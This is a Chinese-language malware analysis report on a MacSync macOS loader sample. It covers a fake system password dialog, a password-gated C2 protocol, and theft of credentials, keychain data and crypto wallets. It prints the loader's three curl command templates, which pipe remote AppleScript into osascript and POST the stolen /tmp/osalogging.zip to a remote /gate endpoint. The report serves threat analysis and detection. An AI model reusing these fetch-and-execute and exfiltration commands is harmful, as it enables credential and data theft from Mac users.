# [sample] MacSync（f80ff072）极简 C 原生 Mach-O 加载器与密码门控动态协议样本剖析

* **攻击类型**：密码框诱导（`macOS` 极简无签名 `Mach-O` 原生加载器 + `pwd` 参数门控服务端动态下发 `osascript` 假系统密码框脚本）
* **活跃时间与地区**：2025–2026 年活跃（2026 年 12 月 6 日分析归档）· 面向全球 `macOS` 桌面端用户（原始档案未披露具体受害国家、感染数量与涉案金额）
* **涉事软件与样本**：
  * **恶意家族**：`MacSync`
  * **载体与文件名**：`f80ff072_f80ff072316e2d62490df743cbd5363bfb6ec5459409cc162d0602f7a1c607bb.macho`（`64` 位 `x86_64` 原生 `Mach-O` 二进制，体积仅 `8,936` 字节，归档 `archive_sha256`：`a6dff89c0831dd986663003470f909004afaa13698ca002672209e58f71c3a1a`）
  * **代码签名**：未签名裸二进制（`signed=false`、`adhoc=false`，无 `CodeDirectory signing_id`、无 `entitlements` 与证书链）
  * **动态链接库与导入符号**：`/usr/lib/libcurl.4.dylib`、`/usr/lib/libSystem.B.dylib`；关键调用符号 `_system`
  * **服务端协议模板（`__cstring` 明文）**：`https://%s/dynamic?txd=%s`、`https://%s/dynamic?txd=%s&pwd=%s`、`https://%s/gate`
  * **本地暂存产物**：`/tmp/osalogging.zip`
  * **SHA-256 哈希**：`f80ff072316e2d62490df743cbd5363bfb6ec5459409cc162d0602f7a1c607bb`
  * **本地样本总库路径**：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacSync_f80ff072316e_f80ff072316e2d62490df743cbd5363bfb6ec5459409cc162d0602f7a1c607bb.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacSync_f80ff072316e2d62.macho`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：极简无资源二进制投递与静态躲避

* **行为序列与强迫交互**：
  1. 攻击者将核心加载器压缩至仅 `8,936` 字节（不足 9 KB）的纯 C 编译 `x86_64 Mach-O` 单文件，内部不携带任何图片、图标、plist 资源或明文密码框字符串，借极简体积与本地零 UI 资源规避粗粒度静态扫描。
  2. 该加载器可独立投递或嵌入复合攻击包（实测亦出现于 `f668ba17` 复合 ZIP 归档中），运行后全部 UI 交互均交由服务端动态下发并由系统宿主 `osascript` 执行，令弹窗在视觉和进程归属上完全脱离原始未签名二进制。
* **真实诱骗原话 / 界面文案**：原文未披露本样本外层投递诱饵页文案（二进制本体不含前端展示界面）。

#### 阶段 2：首次动态请求拉取远端假系统密码框脚本

* **行为序列与强迫交互**：
  1. 加载器启动并初始化主机识别参数后，通过 `_system` 调用预置在 `__cstring` 中的 `curl -k -s -H "api-key: %s" https://%s/dynamic?txd=%s | osascript` 命令模板（域名、令牌与 `api-key` 于运行时动态填入 `%s` 占位符）。
  2. 服务端校验 `txd` 后返回第一轮远端 AppleScript 载荷并直接经管道送入 `osascript` 在内存中解释执行，无需落地临时脚本文件。
  3. 依据 `MacSync` 同源 `/dynamic` 服务端行为链，该远端脚本负责弹出伪造 `System Preferences` / 系统授权密码框向受害者索取开机密码（本样本本地二进制不直接存储弹窗逐字文本，UI 文本由服务端响应决定）。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 远端通过 `| osascript` 管道下发的假系统密码框沿用 `MacSync` 家族话术模板，冒充 `System Preferences` 或系统授权组件要求「输入您的 Mac 登录密码以允许更改 / 继续安装」。

![阶段 2 实景（同家族/同序列参考）：保留 Cancel / OK 伪双按钮的高仿 macOS 系统授权弹窗初态参照](../../../../assets/samples/macos/ref_lab_objsee_coldroot_daemon_auth.png)

#### 阶段 3：`pwd` 参数回传 C2 与密码门控二阶段脚本下发

* **行为序列与强迫交互**：
  1. 当加载器在界面阶段拿到受害者提交的密码（或经 `dscl` 校验错误时由弹窗循环重弹施压）后，触发第二条硬编码命令模板：`"https://%s/dynamic?txd=%s&pwd=%s"`。
  2. 该请求将明文登录密码直接拼接进 URL 查询参数 `pwd=` 回传 C2，由服务端作为门控条件（验证或记录口令后）再向 `osascript` 管道下发定向的二阶段钥匙串解锁与全量窃密脚本。
* **真实诱骗原话 / 界面文案**：同家族假系统框在输错或留空时常切换为 `"Incorrect password. Please try again. (4/10)"` 等递进报错提示，迫使用户交出真实密码。

![阶段 3 实景（同家族/同序列参考）：验密失败后的递进报错重弹提示框（Incorrect password. Please try again. (4/10)）](../../../../assets/samples/macos/ref_lab_datadog_syspref_pwd_retry_step2.png)

#### 阶段 4：窃密归档 `/tmp/osalogging.zip` 上传至 `/gate`

* **行为序列与强迫交互**：
  1. 服务端下发的二阶段窃密脚本完成浏览器凭据、钥匙串密钥与加密钱包收集后，将产物统一打包至 `/tmp/osalogging.zip`。
  2. 加载器通过第三条内置 `curl` 命令模板发起 `POST` 上传，携带 `api-key`、`cl: 0` 请求头及表单字段 `file=@/tmp/osalogging.zip`、`buildtxd=%s`，设定 `300` 秒超时将数据回传至 `https://%s/gate`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段界面文案（该阶段为后台静默外传流程）。

---

### 真实样本静态逆向与代码对抗特征

1. **实测 `Mach-O` 二进制基础信息与动态库依赖**：
   * 文件头魔数：`cffaedfe07000001`（64 位 `x86_64 Mach-O`），总体积 `8,936` 字节，含标准 `__PAGEZERO`、`__TEXT`、`__stubs`、`__cstring` 等段结构。
   * 链接库：`/usr/lib/libcurl.4.dylib`、`/usr/lib/libSystem.B.dylib`；导入符号：`_system`。

2. **实测 `__cstring` 段完整明文协议三件套**：
   ```text
   curl -k -s -H "api-key: %s" https://%s/dynamic?txd=%s | osascript
   curl -k -s -H "api-key: %s" "https://%s/dynamic?txd=%s&pwd=%s" | osascript
   curl -k -X POST -H "api-key: %s" -H "cl: 0" --max-time 300 -F "file=@/tmp/osalogging.zip" -F "buildtxd=%s" https://%s/gate
   ```
   上述三条格式串以完整明文留存于二进制 `__cstring` 段中，直接实证了 `MacSync` 服务端「无密码首轮拉取弹窗 → 带 `pwd` 回传换取二阶段脚本 → `multipart` 上传 `/tmp/osalogging.zip`」的完整交互契约。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无外部独立网页报告（本篇依据 MalwareBazaar 收录实样静态逆向编写，相关事件背景见同目录下 `[事件] Odyssey与MacSync窃密器结合ClickFix与SwiftUI假弹窗接管macOS窃密市场.md`）。
* **真实下载样本**：
  * SHA-256：`f80ff072316e2d62490df743cbd5363bfb6ec5459409cc162d0602f7a1c607bb`（归档 SHA-256：`a6dff89c0831dd986663003470f909004afaa13698ca002672209e58f71c3a1a`）
  * 本地样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacSync_f80ff072316e_f80ff072316e2d62490df743cbd5363bfb6ec5459409cc162d0602f7a1c607bb.zip`
  * 本地解包载荷路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacSync_f80ff072316e2d62.macho`
